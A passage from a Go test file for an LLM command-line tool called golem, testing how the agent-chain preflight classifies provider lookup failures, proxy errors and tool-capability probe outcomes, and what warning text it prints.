package main

import (
	"bufio"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"reflect"
	"regexp"
	"runtime"
	"strings"
	"syscall"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/kstruzzieri/go-llm/agent"
	"github.com/kstruzzieri/go-llm/config"
	"github.com/kstruzzieri/go-llm/configio"
	"github.com/kstruzzieri/go-llm/fingerprint"
	"github.com/kstruzzieri/go-llm/internal/providerbootstrap"
	"github.com/kstruzzieri/go-llm/provider"
)

// ocReg is a capChecker that records every call, in order.
type ocReg struct {
	calls  *[]string
	caps   map[provider.ModelKey]provider.Capability // absent keys resolve with chat|stream
	errs   map[provider.ModelKey]error
	any    map[string][]provider.ModelKey
	anyErr map[string]error
	rec    []provider.ModelKey
	recErr error
}

func (r ocReg) Lookup(_ context.Context, key provider.ModelKey) (*provider.ModelProfile, error) {
	*r.calls = append(*r.calls, "Lookup "+key.String())
	if err := r.errs[key]; err != nil {
		return nil, err
	}
	return r.profile(key), nil
}

func (r ocReg) profile(key provider.ModelKey) *provider.ModelProfile {
	c, ok := r.caps[key]
	if !ok {
		c = provider.CapChat | provider.CapStream
	}
	return &provider.ModelProfile{Key: key, Caps: c}
}

func (r ocReg) LookupAny(_ context.Context, model string) ([]*provider.ModelProfile, error) {
	*r.calls = append(*r.calls, "LookupAny "+model)
	if err := r.anyErr[model]; err != nil {
		return nil, err
	}
	var out []*provider.ModelProfile
	for _, k := range r.any[model] {
		out = append(out, r.profile(k))
	}
	return out, nil
}

func (r ocReg) Recommend(context.Context, provider.RecommendOpts) ([]*provider.ModelProfile, error) {
	*r.calls = append(*r.calls, "Recommend")
	if r.recErr != nil {
		return nil, r.recErr
	}
	var out []*provider.ModelProfile
	for _, k := range r.rec {
		out = append(out, r.profile(k))
	}
	return out, nil
}

// timeoutErr is a net.Error whose Timeout is true.
type timeoutErr struct{}

func (timeoutErr) Error() string   { return "i/o timeout" }
func (timeoutErr) Timeout() bool   { return true }
func (timeoutErr) Temporary() bool { return true }

var (
	keyPM    = provider.ModelKey{Provider: "p", Model: "m"}
	endpoint = fixedEndpoints(map[string]preflightEndpoint{
		"p":      {BaseURL: "http://127.0.0.1:1", ModelsPath: "/v1/models"},
		"oc":     {BaseURL: "https://oc.example/v1", ModelsPath: "/v1/models", Source: "-base-url"},
		"ollama": {BaseURL: "http://127.0.0.1:11434", ModelsPath: "/api/tags"},
	})
)

func wrapped(err error) error { return fmt.Errorf("provider: resolve: %w", err) }

// TestDisplayBaseURL pins the one base_url cleaner: credentials, query and
// fragment dropped; anything CanonicalEndpoint refuses becomes the placeholder.
func TestDisplayBaseURL(t *testing.T) {
	const invalid = "<invalid base_url>"
	for _, tt := range []struct{ raw, want string }{
		{"https://u:p@h:8080/v1?k=x#f", "https://h:8080/v1"},
		{"::bad", invalid},
		{"", invalid},
		{"ftp://h/", invalid},
		{"http://h/a/%2e%2e/b", invalid},
		{"http://h\u3000x:1/v1", `http://h\u3000x:1/v1`},
		{"http://h/a%2Fb", "http://h/a%2Fb"},
	} {
		if got := displayBaseURL(tt.raw); got != tt.want {
			t.Errorf("displayBaseURL(%q) = %q, want %q", tt.raw, got, tt.want)
		}
	}
}

// TestEvalChainEntryOutcomes pins, per cause, the outcome one chain entry
// yields beside today's warning and today's calls.
func TestEvalChainEntryOutcomes(t *testing.T) {
	const hint = `if it supports function calling, add "capabilities": ["chat","generate","stream","tool_call"] to the model entry for "p/m" in models.json`
	listing := lookupDetail{kind: lookupHTTP, operation: "model list (GET /v1/models)", status: 503, endpoint: "http://127.0.0.1:1"}
	for _, tt := range []struct {
		name       string
		caps       provider.Capability
		lookupErr  error
		state      fingerprint.CapProbeState
		resolveErr error
		noResolver bool
		deferProbe bool
		cause      outcomeCause
		lookup     lookupDetail
		capable    bool
		warning    string
		calls      []string
	}{
		{name: "declared", caps: fullCaps, cause: outcomePassed, capable: true, calls: []string{"Lookup p/m"}},
		{name: "probed yes", state: fingerprint.CapProbeYes, cause: outcomePassed, capable: true,
			calls: []string{"Lookup p/m", "ResolveToolCall p/m", "Lookup p/m"}},
		{name: "deferred", deferProbe: true, cause: outcomeDeferred,
			warning: `agent fallback "p/m": tool capability unknown; probed on first use`, calls: []string{"Lookup p/m"}},
		{name: "not listed", lookupErr: notFound857{keyPM}, cause: outcomeNotListed,
			warning: `agent fallback "p/m": provider lookup failed: "model \"m\" not found on \"p\""`, calls: []string{"Lookup p/m"}},
		{name: "no tool call", state: fingerprint.CapProbeNo, cause: outcomeNoToolCall,
			warning: `agent fallback "p/m": model did not produce a tool call when probed; ` + hint,
			calls:   []string{"Lookup p/m", "ResolveToolCall p/m"}},
		{name: "inconclusive", state: fingerprint.CapProbeInconclusive, cause: outcomeInconclusive,
			warning: `agent fallback "p/m": tool-capability check was inconclusive; golem models -probe-all checks the configured agent chain, or declare capabilities to override: ` + hint,
			calls:   []string{"Lookup p/m", "ResolveToolCall p/m"}},
		{name: "not checked", resolveErr: wrapped(provider.ErrAutomaticProbeBudgetExhausted), cause: outcomeNotChecked,
			warning: `agent fallback "p/m": tool capability unknown: the automatic capability checks for this run are used up; the next golem run has a fresh allowance, and golem models -probe-all checks the configured agent chain`,
			calls:   []string{"Lookup p/m", "ResolveToolCall p/m"}},
		{name: "not declared without a resolver", noResolver: true, cause: outcomeNotDeclared,
			warning: `agent fallback "p/m" is not tool-capable (chat|stream|tool_call); ` + hint, calls: []string{"Lookup p/m"}},
		{name: "not declared on an empty state", cause: outcomeNotDeclared,
			warning: `agent fallback "p/m" is not tool-capable (chat|stream|tool_call); ` + hint,
			calls:   []string{"Lookup p/m", "ResolveToolCall p/m"}},
		{name: "store unreadable", resolveErr: wrapped(provider.ErrEvidenceUnreadable), cause: outcomeStoreUnreadable,
			warning: `agent fallback "p/m": tool capability unknown: the capability store could not be read; run again`,
			calls:   []string{"Lookup p/m", "ResolveToolCall p/m"}},
		{name: "unbound", resolveErr: wrapped(provider.ErrEvidenceUnbound), cause: outcomeUnbound,
			warning: `agent fallback "p/m": tool capability unknown: the provider has no evidence binding; check its base_url`,
			calls:   []string{"Lookup p/m", "ResolveToolCall p/m"}},
		{name: "lookup failed", lookupErr: connStatusErr{code: 503}, cause: outcomeLookupFailed, lookup: listing,
			warning: `agent fallback "p/m": cannot reach provider "p" at "http://127.0.0.1:1" (GET /v1/models -> 503 Service Unavailable); check server/base_url`,
			calls:   []string{"Lookup p/m"}},
		{name: "check failed", resolveErr: errors.New("boom"), cause: outcomeCheckFailed,
			lookup:  lookupDetail{operation: "tool check", endpoint: "http://127.0.0.1:1"},
			warning: `agent fallback "p/m": tool-capability probe failed: "boom"; ` + hint,
			calls:   []string{"Lookup p/m", "ResolveToolCall p/m"}},
	} {
		t.Run(tt.name, func(t *testing.T) {
			var calls []string
			reg := ocReg{calls: &calls, caps: map[provider.ModelKey]provider.Capability{}, errs: map[provider.ModelKey]error{}}
			if tt.caps != 0 {
				reg.caps[keyPM] = tt.caps
			}
			if tt.lookupErr != nil {
				reg.errs[keyPM] = tt.lookupErr
			}
			var resolver toolCallResolver = res857{calls: &calls, publish: reg.caps,
				states: map[provider.ModelKey]fingerprint.CapProbeState{keyPM: tt.state},
				errs:   map[provider.ModelKey]error{keyPM: tt.resolveErr}}
			if tt.noResolver {
				resolver = nil
			}
			base := chainOutcome{chain: chainAgent, selector: "p/m", position: 1, chainLen: 2, roles: []string{"r"}}
			res := evalChainEntry(t.Context(), reg, base, "agent", endpoint, resolver, !tt.deferProbe)
			want := base
			want.key, want.cause, want.lookup = keyPM, tt.cause, tt.lookup
			if !reflect.DeepEqual(res.outcomes, []chainOutcome{want}) {
				t.Errorf("outcomes = %+v\nwant %+v", res.outcomes, []chainOutcome{want})
			}
			if res.capable != tt.capable || res.warning != tt.warning {
				t.Errorf("capable %v warning %q\nwant %v %q", res.capable, res.warning, tt.capable, tt.warning)
			}
			if !reflect.DeepEqual(calls, tt.calls) {
				t.Errorf("calls = %q, want %q", calls, tt.calls)
			}
		})
	}
}

// TestNoCapProbeIsNotDeclared pins that a nil resolver (-no-cap-probe) reads
// as not declared, never deferred, even after a capable entry.
func TestNoCapProbeIsNotDeclared(t *testing.T) {
	var calls []string
	a := provider.ModelKey{Provider: "p", Model: "a"}
	reg := ocReg{calls: &calls, caps: map[provider.ModelKey]provider.Capability{a: fullCaps}}
	_, outs, err := preflightToolCapable(t.Context(), reg, chainRoute{chain: []string{"p/a", "p/b"}, label: "agent"}, noEndpoints, nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(outs) != 2 || outs[0].cause != outcomePassed || outs[1].cause != outcomeNotDeclared {
		t.Fatalf("outcomes = %+v; want passed then not declared", outs)
	}
}

// TestNotListedFromErrModelNotFound pins that absence is only the registry's
// positive not-found, never a listing 404.
func TestNotListedFromErrModelNotFound(t *testing.T) {
	for _, tt := range []struct {
		name   string
		err    error
		cause  outcomeCause
		kind   lookupKind
		status int
	}{
		{"wrapped not found", fmt.Errorf("lookup: %w", notFound857{keyPM}), outcomeNotListed, lookupOther, 0},
		{"listing 404", connStatusErr{code: 404}, outcomeLookupFailed, lookupHTTP, 404},
	} {
		t.Run(tt.name, func(t *testing.T) {
			var calls []string
			reg := ocReg{calls: &calls, errs: map[provider.ModelKey]error{keyPM: tt.err}}
			res := evalChainEntry(t.Context(), reg, chainOutcome{selector: "p/m", chainLen: 1}, "agent", endpoint, nil, true)
			if len(res.outcomes) != 1 {
				t.Fatalf("outcomes = %+v", res.outcomes)
			}
			o := res.outcomes[0]
			if o.cause != tt.cause || o.lookup.kind != tt.kind || o.lookup.status != tt.status {
				t.Errorf("outcome = %+v; want cause %d kind %d status %d", o, tt.cause, tt.kind, tt.status)
			}
		})
	}
}

// TestLookupKinds pins how a lookup failure's kind, status and operation are
// classified.
func TestLookupKinds(t *testing.T) {
	refused := &net.OpError{Op: "dial", Net: "tcp", Err: errors.New("connection refused")}
	list := "model list (GET /v1/models)"
	for _, tt := range []struct {
		name   string
		err    error
		want   lookupDetail
		wantPv string
	}{
		{"transport", refused, lookupDetail{kind: lookupTransport, operation: list}, "p"},
		{"transport via url.Error", &url.Error{Op: "Get", URL: "http://x", Err: refused}, lookupDetail{kind: lookupTransport, operation: list}, "p"},
		{"deadline", fmt.Errorf("list: %w", context.DeadlineExceeded), lookupDetail{kind: lookupTimeout, operation: list}, "p"},
		{"net timeout", &url.Error{Op: "Get", URL: "http://x", Err: timeoutErr{}}, lookupDetail{kind: lookupTimeout, operation: list}, "p"},
		{"401", connStatusErr{code: 401}, lookupDetail{kind: lookupHTTP, operation: list, status: 401}, "p"},
		{"403", connStatusErr{code: 403}, lookupDetail{kind: lookupHTTP, operation: list, status: 403}, "p"},
		{"404", connStatusErr{code: 404}, lookupDetail{kind: lookupHTTP, operation: list, status: 404}, "p"},
		{"500", connStatusErr{code: 500}, lookupDetail{kind: lookupHTTP, operation: list, status: 500}, "p"},
		{"malformed reply", fmt.Errorf("decode: %w", &json.SyntaxError{Offset: 3}), lookupDetail{kind: lookupOther, operation: list}, "p"},
		{"model detail", &provider.ModelDetailError{Key: keyPM, Err: connStatusErr{code: 502}},
			lookupDetail{kind: lookupHTTP, operation: "model detail", status: 502}, "p"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			var calls []string
			reg := ocReg{calls: &calls, errs: map[provider.ModelKey]error{keyPM: tt.err}}
			res := evalChainEntry(t.Context(), reg, chainOutcome{selector: "p/m", chainLen: 1}, "agent", endpoint, nil, true)
			tt.want.endpoint = "http://127.0.0.1:1"
			if len(res.outcomes) != 1 || res.outcomes[0].cause != outcomeLookupFailed ||
				res.outcomes[0].lookup != tt.want || res.outcomes[0].key.Provider != tt.wantPv {
				t.Fatalf("outcomes = %+v; want lookup %+v", res.outcomes, tt.want)
			}
		})
	}
}

// TestLookupKindsFromRealErrors pins the transport sub-kinds against the
// errors Go itself returns: a closed port, a name that cannot resolve and an
// untrusted certificate. Unknown transport errors stay lookupTransport.
func TestLookupKindsFromRealErrors(t *testing.T) {
	get := func(t *testing.T, client *http.Client, u string) error {
		t.Helper()
		ctx, cancel := context.WithTimeout(t.Context(), 20*time.Second)
		defer cancel()
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
		if err != nil {
			t.Fatal(err)
		}
		resp, err := client.Do(req)
		if err == nil {
			_ = resp.Body.Close()
			t.Fatalf("GET %s succeeded", u)
		}
		return err
	}
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	closed := "http://" + ln.Addr().String() + "/v1/models"
	_ = ln.Close()
	tlsSrv := httptest.NewTLSServer(http.NotFoundHandler())
	t.Cleanup(tlsSrv.Close)
	loginProxy := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.WriteHeader(http.StatusProxyAuthRequired)
	}))
	t.Cleanup(loginProxy.Close)
	// Every request is proxy-free unless a row names its proxy: a proxy from
	// the developer's environment could answer for any of these hosts.
	direct := &http.Client{Transport: &http.Transport{Proxy: nil}}
	via := func(proxy string) *http.Client {
		u, err := url.Parse(proxy)
		if err != nil {
			t.Fatal(err)
		}
		return &http.Client{Transport: &http.Transport{Proxy: http.ProxyURL(u)}}
	}
	for _, tt := range []struct {
		name string
		err  func(t *testing.T) error
		want lookupKind
	}{
		{"closed port", func(t *testing.T) error { return get(t, direct, closed) }, lookupRefused},
		{"unresolvable host", func(t *testing.T) error {
			return get(t, direct, "http://golem-857-nowhere.invalid/v1/models")
		}, lookupHostNotFound},
		{"untrusted certificate", func(t *testing.T) error { return get(t, direct, tlsSrv.URL) }, lookupCertificate},
		// A failed proxy is not the provider's fault, whatever failed inside.
		{"proxy host unresolvable", func(t *testing.T) error {
			return get(t, via("http://golem-857-proxy.invalid:3128"), "http://127.0.0.1:1/v1/models")
		}, lookupProxy},
		{"proxy port closed", func(t *testing.T) error {
			return get(t, via(strings.TrimSuffix(closed, "/v1/models")), "http://127.0.0.1:1/v1/models")
		}, lookupProxy},
		// golem's own refusals, a denied destination or a refused redirect,
		// arrive inside *url.Error: they are not the network's.
		{"destination denied", func(*testing.T) error {
			return &url.Error{Op: "Get", URL: "https://api.example/v1/models", Err: &provider.DestinationDeniedError{Provider: "oc", Purpose: "agent"}}
		}, lookupOther},
		{"redirect refused", func(*testing.T) error {
			return &url.Error{Op: "Get", URL: "https://api.example/v1/models", Err: provider.ErrRedirectRefused}
		}, lookupOther},
		{"proxy dial timed out", func(*testing.T) error {
			return &url.Error{Op: "Get", URL: "http://x", Err: &net.OpError{Op: "proxyconnect", Net: "tcp", Err: &net.OpError{Op: "dial", Net: "tcp", Err: timeoutErr{}}}}
		}, lookupProxy},
		// Only a proxy answers 407: an http request through a proxy that wants
		// a login gets the status as the provider's answer.
		{"proxy 407 on a plain GET", func(t *testing.T) error {
			ctx, cancel := context.WithTimeout(t.Context(), 20*time.Second)
			defer cancel()
			req, err := http.NewRequestWithContext(ctx, http.MethodGet, "http://127.0.0.1:1/v1/models", nil)
			if err != nil {
				t.Fatal(err)
			}
			resp, err := via(loginProxy.URL).Do(req)
			if err != nil {
				t.Fatalf("GET through the proxy: %v", err)
			}
			_ = resp.Body.Close()
			return connStatusErr{code: resp.StatusCode} // as a provider reports a non-2xx answer
		}, lookupProxy},
		{"other transport", func(*testing.T) error {
			return &url.Error{Op: "Get", URL: "http://x", Err: &net.OpError{Op: "read", Net: "tcp", Err: errors.New("reset")}}
		}, lookupTransport},
		// A URL that does not parse (url.Parse's *url.Error, Op "parse")
		// never left the machine.
		{"request with a malformed URL", func(*testing.T) error {
			_, err := http.NewRequest(http.MethodGet, "http://x/%zz", nil)
			return err
		}, lookupOther},
		// A resolver that answered "no such host" is a wrong name; one that
		// could not answer (offline, SERVFAIL) says nothing about the name.
		{"name not found", func(*testing.T) error {
			return &url.Error{Op: "Get", URL: "http://x", Err: &net.OpError{Op: "dial", Net: "tcp", Err: &net.DNSError{Err: "no such host", Name: "x", IsNotFound: true}}}
		}, lookupHostNotFound},
		{"resolver failed", func(*testing.T) error {
			return &url.Error{Op: "Get", URL: "http://x", Err: &net.OpError{Op: "dial", Net: "tcp", Err: &net.DNSError{Err: "server misbehaving", Name: "x", IsTemporary: true}}}
		}, lookupTransport},
	} {
		t.Run(tt.name, func(t *testing.T) {
			e := tt.err(t)
			if got, _ := classifyLookup(fmt.Errorf("provider: list: %w", e)); got != tt.want {
				t.Errorf("classifyLookup(%v) = %d, want %d", e, got, tt.want)
			}
		})
	}
}

// A rejected CONNECT loses its status type in net/http. A successful CONNECT
// can also be followed by an upstream TLS handshake that never finishes.
func TestProxyCONNECTOutcomes(t *testing.T) {
	const endpoint = "https://api.example/v1"
	proxy := http.ProxyURL(&url.URL{Scheme: "http", Host: "proxy.example:3128"})
	resolve := fixedEndpoints(map[string]preflightEndpoint{"remote": {BaseURL: endpoint, Proxy: proxy}})
	for _, tt := range []struct {
		connectStatus int
		want          lookupKind
	}{
		{http.StatusProxyAuthRequired, lookupTransportViaProxy},
		{http.StatusOK, lookupTimeoutViaProxy},
	} {
		t.Run(http.StatusText(tt.connectStatus), func(t *testing.T) {
			clientSide, proxySide := net.Pipe()
			t.Cleanup(func() { _ = proxySide.Close() })
			client := &http.Client{Transport: &http.Transport{
				Proxy: proxy, TLSHandshakeTimeout: 250 * time.Millisecond,
				DialContext: func(context.Context, string, string) (net.Conn, error) { return clientSide, nil },
			}}
			ctx, cancel := context.WithTimeout(t.Context(), 5*time.Second)
			defer cancel()
			req, err := http.NewRequestWithContext(ctx, http.MethodGet, endpoint+"/models", nil)
			if err != nil {
				t.Fatal(err)
			}
			done := make(chan error, 1)
			go func() {
				resp, err := client.Do(req)
				if resp != nil {
					_ = resp.Body.Close()
				}
				done <- err
			}()
			if err := proxySide.SetDeadline(time.Now().Add(5 * time.Second)); err != nil {
				t.Fatal(err)
			}
			connect, err := http.ReadRequest(bufio.NewReader(proxySide))
			if err != nil || connect.Method != http.MethodConnect {
				t.Fatalf("expected CONNECT, got %v, %v", connect, err)
			}
			if _, err := fmt.Fprintf(proxySide, "HTTP/1.1 %d %s\r\n\r\n", tt.connectStatus, http.StatusText(tt.connectStatus)); err != nil {
				t.Fatal(err)
			}
			if tt.connectStatus == http.StatusOK {
				_, _ = io.Copy(io.Discard, proxySide) // accept the ClientHello; the upstream never answers
			}
			requestErr := <-done
			if got := lookupDetailFor(resolve, "remote", "", requestErr); got.kind != tt.want {
				t.Errorf("lookup kind = %d, want %d (request error %v)", got.kind, tt.want, requestErr)
			}
		})
	}
}

func TestProxiedLookupKind(t *testing.T) {
	through := http.ProxyURL(&url.URL{Scheme: "http", Host: "proxy.example:3128"})
	direct := func(*http.Request) (*url.URL, error) { return nil, nil }
	for _, tt := range []struct {
		name     string
		kind     lookupKind
		endpoint string
		proxy    func(*http.Request) (*url.URL, error)
		want     lookupKind
	}{
		{"no answer through the proxy", lookupTransport, "https://api.example/v1", through, lookupTransportViaProxy},
		{"no answer in time through the proxy", lookupTimeout, "https://api.example/v1", through, lookupTimeoutViaProxy},
		{"confirmed proxy failure", lookupProxy, "https://api.example/v1", through, lookupProxy},
		{"no answer, no proxy", lookupTransport, "https://api.example/v1", direct, lookupTransport},
		{"no answer in time, no proxy", lookupTimeout, "https://api.example/v1", direct, lookupTimeout},
		{"refused is the server's own", lookupRefused, "https://api.example/v1", through, lookupRefused},
		{"an HTTP answer is the server's own", lookupHTTP, "https://api.example/v1", through, lookupHTTP},
		{"no endpoint", lookupTransport, "", through, lookupTransport},
		// Production strips the proxy for a local destination (canonical,
		// lowercased host); Go's own exemption is the exact "localhost" only.
		{"capitalized loopback host", lookupTimeout, "http://Localhost:8080", through, lookupTimeout},
		{"loopback address", lookupTransport, "http://127.0.0.1:8080", through, lookupTransport},
		{"an endpoint golem refuses", lookupTransport, "ftp://api.example/v1", through, lookupTransport},
	} {
		if got := proxiedKind(tt.kind, tt.endpoint, tt.proxy); got != tt.want {
			t.Errorf("%s: proxiedKind = %d, want %d", tt.name, got, tt.want)
		}
	}
}

// TestLookupDetailUsesTheEndpointsProxy pins the wiring: a failed lookup's
// kind is decided with the proxy func its endpoint carries, so a remote
// endpoint sent through a proxy records that route and a loopback one, whose
// transport strips the proxy, keeps its original kind.
func TestLookupDetailUsesTheEndpointsProxy(t *testing.T) {
	through := func(*http.Request) (*url.URL, error) {
		return &url.URL{Scheme: "http", Host: "proxy.example:3128"}, nil
	}
	resolve := fixedEndpoints(map[string]preflightEndpoint{
		"remote": {BaseURL: "https://api.example/v1", ModelsPath: "/v1/models", Proxy: through},
		"local":  {BaseURL: "http://Localhost:8080", ModelsPath: "/v1/models", Proxy: through},
	})
	noAnswer := &url.Error{Op: "Get", URL: "https://api.example/v1/models", Err: &net.OpError{Op: "read", Net: "tcp", Err: errors.New("reset")}}
	for prov, want := range map[string]lookupKind{"remote": lookupTransportViaProxy, "local": lookupTransport} {
		o := lookupOutcome(chainOutcome{selector: prov + "/m", key: provider.ModelKey{Provider: prov, Model: "m"}, chainLen: 1}, resolve, noAnswer)
		if o.cause != outcomeLookupFailed || o.lookup.kind != want {
			t.Errorf("%s: lookup = %+v, want kind %d", prov, o.lookup, want)
		}
	}
}

// TestLookupFailuresGroupByProvider pins that a down provider's entries are
// one entry naming its models, while two providers stay two entries.
func TestLookupFailuresGroupByProvider(t *testing.T) {
	refused := &url.Error{Op: "Get", URL: "http://127.0.0.1:1/v1/models", Err: &net.OpError{Op: "dial", Net: "tcp", Err: &os.SyscallError{Syscall: "connect", Err: syscall.ECONNREFUSED}}}
	chainOf := func(prov func(i int) string, n int) ([]string, map[provider.ModelKey]error) {
		var chain []string
		errs := map[provider.ModelKey]error{}
		for i := range n {
			k := provider.ModelKey{Provider: prov(i), Model: fmt.Sprintf("m%d", i)}
			chain, errs[k] = append(chain, k.String()), refused
		}
		return chain, errs
	}
	onP := func(int) string { return "p" }
	rf := copyFacts(t, true, false, false)
	for _, tt := range []struct {
		name  string
		chain func() ([]string, map[provider.ModelKey]error)
		want  []string
	}{
		{"two on one provider", func() ([]string, map[provider.ModelKey]error) { return chainOf(onP, 2) },
			[]string{"p refused the connection at http://127.0.0.1:1 for 2 models: m0, m1"}},
		{"ten on one provider", func() ([]string, map[provider.ModelKey]error) { return chainOf(onP, 10) },
			[]string{"p refused the connection at http://127.0.0.1:1 for 10 models: m0, m1, m2, m3, m4, m5, m6, m7, m8, m9"}},
		{"two providers", func() ([]string, map[provider.ModelKey]error) {
			return chainOf(func(i int) string { return []string{"p", "oc"}[i] }, 2)
		}, []string{"p refused the connection at http://127.0.0.1:1 for p/m0 (primary)", "oc refused the connection at https://oc.example/v1 for oc/m1 (fallback 1)"}},
	} {
		t.Run(tt.name, func(t *testing.T) {
			chain, errs := tt.chain()
			var calls []string
			_, outs, err := preflightToolCapable(t.Context(), ocReg{calls: &calls, errs: errs}, chainRoute{chain: chain, label: "agent"}, endpoint, nil)
			if err == nil {
				t.Fatal("preflight passed")
			}
			var got []string
			for _, e := range outcomeEntries(groupOutcomes(outs, rf, false), callerFatal, rf) {
				got = append(got, partsText(e.headline))
			}
			if !reflect.DeepEqual(got, tt.want) {
				t.Errorf("headlines =\n%q\nwant\n%q", got, tt.want)
			}
		})
	}
}

// outcomeBundle bootstraps cfg with golem's evidence log attached.
func outcomeBundle(t *testing.T, root string, cfg *config.Config) *providerbootstrap.Bundle {
	t.Helper()
	h := mcOpen(t, root)
	t.Cleanup(func() { _ = h.Close() })
	b, err := providerbootstrap.New(t.Context(), providerbootstrap.Options{Config: cfg, EvidenceLog: h.Log()})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = b.Close() })
	return b
}

// TestNoToolCallSourceNeutral pins that a recorded no reads the same whether a
// declaration, native metadata or a probe recorded it.
func TestNoToolCallSourceNeutral(t *testing.T) {
	rf := copyFacts(t, true, false, false)
	for _, tt := range []struct {
		name  string
		setup func(t *testing.T, srv *mcServer, e mcEnv) *config.Config
	}{
		{"declaration", func(t *testing.T, srv *mcServer, e mcEnv) *config.Config {
			srv.ids = []string{"m"}
			return lcConfig(srv.URL, "openai-compat", []string{"chat", "generate", "stream"})
		}},
		{"native metadata", func(t *testing.T, srv *mcServer, e mcEnv) *config.Config {
			srv.tags = []mcTag{{"m", "sha256:d1"}}
			srv.setCaps(`["completion"]`)
			return lcConfig(srv.URL, "ollama", nil)
		}},
		{"probe", func(t *testing.T, srv *mcServer, e mcEnv) *config.Config {
			srv.ids = []string{"m"}
			mcSeed(t, e.root, mcToolAnswers(t, srv.URL, "m", fingerprint.CapProbeNo, time.Now().Add(-time.Hour))...)
			return lcConfig(srv.URL, "openai-compat", nil)
		}},
	} {
		t.Run(tt.name, func(t *testing.T) {
			srv := newMCServer(t)
			e := newMCEnv(t, "{}")
			b := outcomeBundle(t, e.root, tt.setup(t, srv, e))
			_, outs, err := preflightToolCapable(t.Context(), b.Models, chainRoute{chain: []string{"lc/m"}, label: "agent"}, noEndpoints, b.Models)
			if err == nil || len(outs) != 1 || outs[0].cause != outcomeNoToolCall {
				t.Fatalf("preflight = %+v, %v; want one no-tool-call outcome", outs, err)
			}
			if got := entryTextOf(outcomeEntry(outs, callerFatal, rf)).headline; got != "lc/m is recorded as not calling tools" {
				t.Errorf("headline = %q", got)
			}
			if tt.name == "declaration" && srv.totalChecks() != 0 {
				t.Errorf("a declaration sent %d checks", srv.totalChecks())
			}
		})
	}
}

// lcConfig is provider "lc" at url with one agent role for model "m".
func lcConfig(url, format string, caps []string) *config.Config {
	return &config.Config{
		Providers: map[string]config.ProviderConfig{"lc": {BaseURL: url, APIFormat: format}},
		Models:    map[string]config.ModelConfig{"r0": {Name: "m", Provider: "lc", Type: "dense", Capabilities: caps}},
		Defaults:  map[string]string{"agent": "r0"},
	}
}

// TestProviderlessCopy pins that an outcome with no provider never prints an
// empty name.
func TestProviderlessCopy(t *testing.T) {
	rf := copyFacts(t, true, false, false)
	var calls []string
	reg := ocReg{calls: &calls, anyErr: map[string]error{"bare": errors.New("provider: lookup any \"bare\": all providers failed: boom")},
		recErr: errors.New("provider: recommend: provider: model registry: all 2 providers failed")}
	_, outs, _ := preflightToolCapable(t.Context(), reg, chainRoute{chain: []string{"bare"}, label: "agent"}, endpoint, nil)
	got := entryTextOf(outcomeEntry(outs, callerFatal, rf))
	servers := "check that lit is running, or fix its base_url in ~/proj/models.json; check that oc is running at https://oc.example/v1, or fix -base-url; " +
		"check that ollama is running at http://127.0.0.1:11434, or fix its base_url in ~/proj/models.json; check that p is running at http://127.0.0.1:1, or fix its base_url in ~/proj/models.json"
	if got.headline != "no configured provider could look up bare" || got.fix != servers {
		t.Errorf("aggregate lookup entry = %+v", got)
	}
	_, outs, _ = preflightToolCapable(t.Context(), reg, chainRoute{label: "agent"}, endpoint, &fakeToolResolver{})
	got = entryTextOf(outcomeEntry(outs, callerFatal, rf))
	if got.headline != "model recommendation could not list any models" || got.fix != servers {
		t.Errorf("recommendation entry = %+v", got)
	}
}

// TestProbeAuthFailure pins that a check refused with 401 after a good listing
// names the key source, not the declaration repair.
func TestProbeAuthFailure(t *testing.T) {
	srv := newMCServer(t)
	srv.ids = []string{"a"}
	srv.reply = failChecks("a", http.StatusUnauthorized)
	e := newMCEnv(t, mcConfig(srv.URL, "openai-compat", "a"))
	b := activatedBundle(t, e, srv, io.Discard, "a")
	_, outs, err := preflightToolCapable(t.Context(), b.Models, chainRoute{chain: []string{"lc/a"}, label: "agent"}, noEndpoints, b.Models)
	if err == nil || len(outs) != 1 || outs[0].cause != outcomeCheckFailed || outs[0].lookup.kind != lookupHTTP || outs[0].lookup.status != 401 {
		t.Fatalf("preflight = %+v, %v; want a 401 check failure", outs, err)
	}
	rf := newRepairFacts(lcConfig(srv.URL, "openai-compat", nil), config.Origin{Path: "/x/models.json"}, true, repairRun{}, noEndpoints)
	rf.keySourceFor = func(string) (string, bool) { return "$LC_KEY", false }
	got := entryTextOf(outcomeEntry(outs, callerFatal, rf))
	if got.headline != "lc refused the tool check for lc/a (HTTP 401)" || got.fix != "check its api key ($LC_KEY)" {
		t.Errorf("entry = %+v", got)
	}
}

// TestDirectSelectorRepairs pins that /model set p/m names no role, even one
// using the same model.
func TestDirectSelectorRepairs(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home) // os.UserHomeDir on Windows
	cfg := func(caps []string) *config.Config {
		return &config.Config{
			Providers: map[string]config.ProviderConfig{"p": {BaseURL: "http://127.0.0.1:1", APIFormat: "openai-compat"}},
			Models:    map[string]config.ModelConfig{"swap": {Name: "m", Provider: "p", Type: "dense", Capabilities: caps}},
			Defaults:  map[string]string{"agent": "swap"},
		}
	}
	origin := config.Origin{Path: filepath.Join(home, "proj", "models.json")}
	missing := chainOutcome{chain: chainAgent, selector: "p/m", key: keyPM, chainLen: 1, cause: outcomeNotListed}
	if got := entryTextOf(outcomeEntry([]chainOutcome{missing}, callerSwitchRefused, newRepairFacts(cfg(nil), origin, true, repairRun{readsSaved: true}, noEndpoints))); got.fix != "pick a model name p lists" || strings.Contains(got.fix, "swap") {
		t.Errorf("missing direct selector fix = %q", got.fix)
	}
	noTool := missing
	noTool.cause = outcomeInconclusive // a check -probe-all can redo
	decl := `if you know it calls tools, declare "chat", "stream" and "tool_call" for p/m in ~/proj/models.json, then restart golem (see docs/golem.md, Capability checks)`
	pointer := "; or have golem test it: golem models -probe-all, run with the same config and server flags (see docs/golem.md, Capability checks)"
